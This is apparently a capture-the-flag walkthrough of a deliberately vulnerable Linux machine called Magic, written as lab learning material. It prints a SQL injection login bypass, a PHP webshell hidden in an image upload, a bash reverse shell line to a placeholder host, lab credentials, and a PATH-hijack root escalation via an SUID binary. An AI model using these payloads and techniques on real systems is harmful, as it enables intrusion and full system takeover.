# Magic
# Machine Info
Magic is an easy difficulty Linux machine that features a custom web application. A SQL injection vulnerability in the login form is exploited, in order to bypass the login and gain access to an upload page. Weak whitelist validation allows for uploading a PHP webshell, which is used to gain command execution. The MySQL database is found to contain plaintext credentials, which are re-used for lateral movement. A path hijacking vector combined with assigned SUID permissions leads to full system compromise.

# Reconnaissance
## nmap
```
nmap -sCV 10.129.110.6 -o magic.out --min-rate 10000 -p- -Pn
Starting Nmap 7.95 ( https://nmap.org ) at 2026-12-02 19:33 EST
Nmap scan report for 10.129.110.6
Host is up (0.064s latency).
Not shown: 65533 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 06:d4:89:bf:51:f7:fc:0c:f9:08:5e:97:63:64:8d:ca (RSA)
|   256 11:a6:92:98:ce:35:40:c7:29:09:4f:6c:2d:74:aa:66 (ECDSA)
|_  256 71:05:99:1f:a8:1b:14:d6:03:85:53:f8:78:8e:cb:88 (ED25519)
80/tcp open  http    Apache httpd 2.4.29 ((Ubuntu))
|_http-server-header: Apache/2.4.29 (Ubuntu)
|_http-title: Magic Portfolio
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 16.25 seconds
```
The `nmap` scan revealed that port `22` (SSH) and `80` (HTTP) were open on the target.

# Enumeration
## HTTP - TCP 80
<img width="1068" height="1016" alt="image" src="https://github.com/user-attachments/assets/5af1e080-bda6-4d4d-9273-bbed5e07ccd2" />
<img width="1083" height="759" alt="image" src="https://github.com/user-attachments/assets/aba136ec-1840-4ce5-a8c8-da14f6030a72" />

On the website, there are several image files and a login button. Clicking the `login` button brings up the login page.

<img width="641" height="359" alt="image" src="https://github.com/user-attachments/assets/68ec825c-939b-407b-8641-357d739e4a62" />

Common simple credentials such as `admin`:`admin`, `admin`:`password`, and others were attempted, but nothing worked.

---
### Directory Brute-Force
<img width="721" height="948" alt="image" src="https://github.com/user-attachments/assets/f8a2dbd5-6742-4d5e-a685-edc19422ea2d" />
<img width="861" height="787" alt="image" src="https://github.com/user-attachments/assets/a7042a3f-fae4-4c91-9c2f-d8ab5e11f7c0" />

The `Directory Brute-Force` scan revealed several directories. There are multiple uploaded images in the `/images/uploads` directory.

---
### SQLi
<img width="464" height="267" alt="image" src="https://github.com/user-attachments/assets/3c48bfef-79bc-4e21-8a77-0cc5423c5c60" />
<img width="607" height="377" alt="image" src="https://github.com/user-attachments/assets/4f59257e-73fa-479b-a8af-ef83b24cbfe9" />
<img width="880" height="738" alt="image" src="https://github.com/user-attachments/assets/712df762-c2fa-4288-bf76-f2a7f3b27254" />

Empty credentials were not accepted on the `login` page, so the `SQLi` payload `' or 1=1 -- -` was sent through `Burp Suite`. It successfully bypassed the login and opened the `upload` page.

<img width="360" height="348" alt="image" src="https://github.com/user-attachments/assets/174a1f5a-da56-415b-bec2-5da01b7135c6" />
<img width="585" height="97" alt="image" src="https://github.com/user-attachments/assets/476ea52f-3cee-407f-983d-30e9b6fbfdd0" />
  
A text file upload was attempted but failed. Changing the `Content-Type` to `image/jpg` was also unsuccessful.

<img width="206" height="32" alt="image" src="https://github.com/user-attachments/assets/df38b996-a82a-4320-9cc2-703339ece8fa" />\
<img width="276" height="66" alt="image" src="https://github.com/user-attachments/assets/e1021733-63a8-459b-8416-79372b203889" />
<img width="976" height="664" alt="image" src="https://github.com/user-attachments/assets/7b65a3dd-472b-4ef9-a95e-4b7d1998df7a" />

A modified `JPG` with embedded `PHP` code was uploaded. Running the `whoami` command had no effect. The original image was still displayed.

<img width="577" height="488" alt="image" src="https://github.com/user-attachments/assets/fc2a43b1-379f-49df-a863-bb984d782844" />
<img width="639" height="143" alt="image" src="https://github.com/user-attachments/assets/f45ef26f-d0b8-4078-8b76-9ff1e669a773" />

After changing the file name to `.php.jpg`, the command ran successfully and returned the output of `id`.

---
### Shell
<img width="1138" height="156" alt="image" src="https://github.com/user-attachments/assets/c4536c75-d3bd-4ebf-bec4-4697a01e4753" />
<img width="466" height="206" alt="image" src="https://github.com/user-attachments/assets/6b71f36e-e5ea-449a-b404-0e38829ffde2" />

To obtain a shell, the command `bash -c 'bash -i >& /dev/tcp/IP_ADDR/PORT 0>&1'` was executed and a shell was successfully obtained.

---
# Shell as theseus
## Enumeration
<img width="443" height="145" alt="image" src="https://github.com/user-attachments/assets/08f02a13-2279-4f22-b96d-08e45eba6e85" />

During enumeration, `LinPEAS` was uploaded and executed, but nothing useful was found. However, in the `/var/www/Magic` directory, there is a `db.php5` file containing the credentials `theseus` : `iamkingtheseus`.

<img width="374" height="73" alt="image" src="https://github.com/user-attachments/assets/977d51ca-3339-4dfe-a4dc-e90b3f68fc16" />

Trying to change to that user with the given credentials was unsuccessful.

<img width="521" height="54" alt="image" src="https://github.com/user-attachments/assets/357d7e07-0115-4825-bf6d-bb406809d12c" />
<img width="659" height="730" alt="image" src="https://github.com/user-attachments/assets/a352418a-a28b-49c0-8a74-508b1aa0c19a" />

To connect to `MySQL` on `localhost`, `Chisel` was uploaded and the previously found credentials were used. In the `Magic` database, the login table was discovered, which contained the new credentials `admin` : `Th3s3usW4sK1ng`.

<img width="284" height="95" alt="image" src="https://github.com/user-attachments/assets/ff7c8b59-1f58-4758-b55a-549bb8041b68" />\
<img width="662" height="35" alt="image" src="https://github.com/user-attachments/assets/aa0275e1-a41b-46f2-a121-064e753efafe" />

With the credentials, login as user `theseus` was successful, and the `user.txt` flag was obtained.

---
# Shell as root
## Enumeration
<img width="706" height="69" alt="image" src="https://github.com/user-attachments/assets/06035eed-1c4a-4f97-8218-45c6bcbd9a08" />
<img width="435" height="38" alt="image" src="https://github.com/user-attachments/assets/4c80e98a-cacd-45b7-a9ab-6b2744449949" />

From the `LinPEAS` output, the user was found to be in the `users` group. The `SUID` bit was subsequently set for `/bin/sysinfo`.

<img width="964" height="1264" alt="image" src="https://github.com/user-attachments/assets/517edf8c-4777-41e4-a15a-b0bef63c6a36" />

After executing `/bin/sysinfo`, it showed a lot of information.

<img width="358" height="35" alt="image" src="https://github.com/user-attachments/assets/0279a7d1-d3e5-4f8b-b4ef-e3ba376392b5" />\
<img width="445" height="117" alt="image" src="https://github.com/user-attachments/assets/1570ee4d-8693-4c77-8c8d-76e1afdde82e" />

To check what `/bin/sysinfo` uses, strings `/bin/sysinfo` was executed, which showed that it calls `fdisk`. Since it doesn’t specify the full path, it is possible to execute a malicious `fdisk` from `/tmp/fdisk` or the current directory.

---
## fdisk
<img width="307" height="90" alt="image" src="https://github.com/user-attachments/assets/8575babc-ba13-43aa-b223-1067a8d3a61b" />
<img width="840" height="82" alt="image" src="https://github.com/user-attachments/assets/a39e0330-18fa-466f-ba46-e483027d4a33" />
<img width="617" height="184" alt="image" src="https://github.com/user-attachments/assets/fff36993-c9df-44b1-a0a0-7b20b214e3a7" />
<img width="233" height="42" alt="image" src="https://github.com/user-attachments/assets/c366f84d-d0ac-4541-afa9-ad95631b8380" />

A custom `fdisk` was created that copies `/bin/bash` to `/tmp/toy` and sets `chmod 4777` so anyone can execute it as `root`. Then `/tmp` was added to `$PATH`. After all the setup, `sysinfo` was executed and it created `toy`. Running `/tmp/toy -p` successfully gave a `root` shell, and the `root.txt` flag was found.
